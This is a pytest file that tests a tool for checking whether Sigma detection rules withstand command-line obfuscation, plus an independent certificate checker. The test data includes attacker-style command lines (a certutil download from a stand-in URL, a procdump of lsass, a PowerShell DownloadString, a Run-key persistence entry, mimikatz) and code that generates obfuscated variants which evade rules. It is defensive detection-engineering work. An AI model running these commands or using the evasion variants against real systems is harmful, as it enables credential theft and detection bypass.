"""Tests for obfuscation-robustness analysis and its independent checker.

The decisive test is :func:`test_bruteforce_agreement`: for small rules and commands it enumerates
a bounded, concrete subset of the obfuscation closure, evaluates each variant with the independent
matcher, and checks the decision procedure never contradicts that ground truth -- a ROBUST verdict
implies every enumerated variant still matches, and whenever an enumerated variant evades the
verdict is never ROBUST.
"""
import itertools
import os
import sys

import pytest

sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "independent", "robustness-checker"))

from ruleproof import sigma, matcher, obfuscation as ob, robustness as rb
import check_robustness as chk


def rule(detection, logsource=None):
    doc = {"title": "t", "logsource": logsource or {"category": "process_creation", "product": "windows"},
           "detection": dict(detection, condition="sel") if "condition" not in detection else detection}
    r = sigma.compile_rule(doc)
    assert not r.error, r.error
    return r


# --------------------------------------------------------------------------- basic verdicts
def test_evadable_contains_quote():
    r = rule({"sel": {"CommandLine|contains|all": ["certutil", "urlcache"]}})
    ev = {"CommandLine": "certutil.exe -urlcache -f http://e/x out"}
    res = rb.robustness(r, ev, ob.profile("q", ["quote_insertion"]))
    assert res.verdict == rb.EVADABLE
    # the witness is confirmed by the independent matcher to miss the rule
    assert matcher.evaluate(r.doc, dict(ev, CommandLine=res.witness)) is False
    # and removing the inserted quotes restores the original command
    assert res.witness.replace('"', "") == ev["CommandLine"]


def test_robust_when_no_commandline_dependence():
    r = rule({"sel": {"Image|endswith": "\\mimikatz.exe"}})
    ev = {"Image": "C:\\t\\mimikatz.exe", "CommandLine": "mimikatz.exe x"}
    res = rb.robustness(r, ev, ob.profile("argf", ["char_insertion", "quote_insertion"]))
    assert res.verdict == rb.ROBUST
    assert res.cert["kind"] == "no_target_dependence"


def test_random_case_robust_under_case_insensitive_semantics():
    r = rule({"sel": {"CommandLine|contains": "DownloadString"}})
    ev = {"CommandLine": "iex (New-Object Net.WebClient).DownloadString(1)"}
    res = rb.robustness(r, ev, ob.profile("case", ["random_case"]))
    assert res.verdict == rb.ROBUST


def test_cased_atom_evadable_by_case():
    r = rule({"sel": {"CommandLine|contains|cased": "DownloadString"}})
    ev = {"CommandLine": "x DownloadString y"}
    res = rb.robustness(r, ev, ob.profile("case", ["random_case"]))
    assert res.verdict == rb.EVADABLE
    assert matcher.evaluate(r.doc, dict(ev, CommandLine=res.witness)) is False


def test_undetermined_requires_true_positive():
    r = rule({"sel": {"CommandLine|contains": "certutil"}})
    res = rb.robustness(r, {"CommandLine": "notepad.exe"}, ob.profile("q", ["quote_insertion"]))
    assert res.verdict == rb.UNDETERMINED


# --------------------------------------------------------------------------- certificate round-trip
def _roundtrip_cert(res):
    import json
    return json.loads(json.dumps(res.cert))


def test_robust_certificate_confirmed_by_independent_checker():
    for det, ev, prof in [
        ({"sel": {"CommandLine|contains": "mimikatz"}}, {"CommandLine": "a mimikatz b"},
         ob.profile("case", ["random_case"])),
        ({"sel": {"Image|endswith": "\\x.exe"}}, {"Image": "C:\\x.exe", "CommandLine": "x.exe y"},
         ob.profile("argf", ["char_insertion", "quote_insertion"])),
    ]:
        res = rb.robustness(rule(det), ev, prof)
        assert res.verdict == rb.ROBUST
        verdict, _ = chk.check(_roundtrip_cert(res))
        assert verdict == "CONFIRMED"


def test_forged_certificate_refuted():
    # A truthful ROBUST certificate (case-only) whose profile is swapped for one that evades.
    r = rule({"sel": {"CommandLine|contains|all": ["certutil", "urlcache"]}})
    ev = {"CommandLine": "certutil.exe -urlcache -f http://e/x out"}
    res = rb.robustness(r, ev, ob.profile("case", ["random_case"]))
    assert res.verdict == rb.ROBUST
    forged = _roundtrip_cert(res)
    forged["profile"] = ob.profile("q", ["quote_insertion"]).to_spec()
    verdict, _ = chk.check(forged)
    assert verdict == "REFUTED"


# --------------------------------------------------------------------------- profile serialisation
def test_profile_spec_roundtrip_preserves_closure():
    import json
    p = ob.profile("all", ["char_insertion", "quote_insertion", "option_char_substitution", "exe_drop"])
    p2 = ob.Profile.from_spec(json.loads(json.dumps(p.to_spec())))
    cmd = "reg.exe add HKCU\\Run -v x -d calc.exe"
    n1, n2 = p.closure_nfa(cmd), p2.closure_nfa(cmd)
    for t in [cmd, "reg.exe add HKCU\\Run -v x -d calc.ex", "reg.exe /v x", "REG.EXE add x"]:
        assert n1.accepts(t) == n2.accepts(t)


# --------------------------------------------------------------------------- brute-force soundness
def _bounded_closure(command, classes, max_variants=60000):
    """A concrete finite subset of tau(command): independent per-token-character options.

    * quote_insertion: optional single '"' after each arg/value character.
    * random_case: each letter in either case.
    * char_insertion: optional single zero-width space (U+200B) after each arg/value character.
    Only short commands are used in tests so the product stays small.
    """
    toks = {t.start: t for t in ob.tokenize(command)}
    has_q = "quote_insertion" in classes
    has_case = "random_case" in classes
    has_ins = "char_insertion" in classes
    slots = []  # each slot: list of possible strings at that position
    i, n = 0, len(command)
    while i < n:
        tok = toks.get(i)
        if tok is None:
            slots.append([command[i]])
            i += 1
            continue
        for k, ch in enumerate(tok.text):
            if k and tok.kind in ("argument", "value"):
                if has_ins:
                    slots.append(["", "\u200b"])
                if has_q:
                    slots.append(["", '"'])
            if has_case and ch.lower() != ch.upper():
                slots.append([ch.lower(), ch.upper()])
            else:
                slots.append([ch])
        i += len(tok.text)
    total = 1
    for s in slots:
        total *= len(s)
    if total > max_variants:
        pytest.skip(f"closure subset too large ({total})")
    for combo in itertools.product(*slots):
        yield "".join(combo)


@pytest.mark.parametrize("det,command,classes", [
    ({"sel": {"CommandLine|contains|all": ["certutil", "url"]}}, "certutil url x", ["quote_insertion"]),
    ({"sel": {"CommandLine|contains": " -ma"}}, "procdump -ma lsass", ["quote_insertion", "char_insertion"]),
    ({"sel": {"CommandLine|contains": "whoami"}}, "cmd whoami", ["random_case"]),
    ({"sel": {"CommandLine|contains|cased": "Whoami"}}, "cmd Whoami", ["random_case"]),
    ({"sel": {"CommandLine|contains|all": ["add", "run"]}}, "reg add run", ["quote_insertion", "char_insertion"]),
])
def test_bruteforce_agreement(det, command, classes):
    r = rule(det)
    ev = {"CommandLine": command}
    assert matcher.evaluate(r.doc, ev) is True, "seed must be a true positive"
    prof = ob.profile("t", classes)
    res = rb.robustness(r, ev, prof)
    variants = list(_bounded_closure(command, classes))
    evaders = [v for v in variants if matcher.evaluate(r.doc, dict(ev, CommandLine=v)) is False]
    if res.verdict == rb.ROBUST:
        assert not evaders, f"ROBUST but {len(evaders)} enumerated variant(s) evade, e.g. {evaders[:1]!r}"
    if evaders:
        assert res.verdict != rb.ROBUST, "enumerated evasion exists but verdict is ROBUST"
    if res.verdict == rb.EVADABLE:
        assert matcher.evaluate(r.doc, dict(ev, CommandLine=res.witness)) is False


def test_checker_declines_argfuscator_profiles():
    cert = {"schema": "ruleproof-robustness-cert-v1", "claim": "ROBUST", "kind": "emptiness",
            "command": "x -a", "phi": {"op": "true"},
            "profile": {"name": "argfuscator:x#0", "semantics": "argfuscator-exact-v2",
                        "modifiers": []}}
    verdict, why = chk.check(cert)
    assert verdict == "INCONCLUSIVE" and "argfuscator" in why
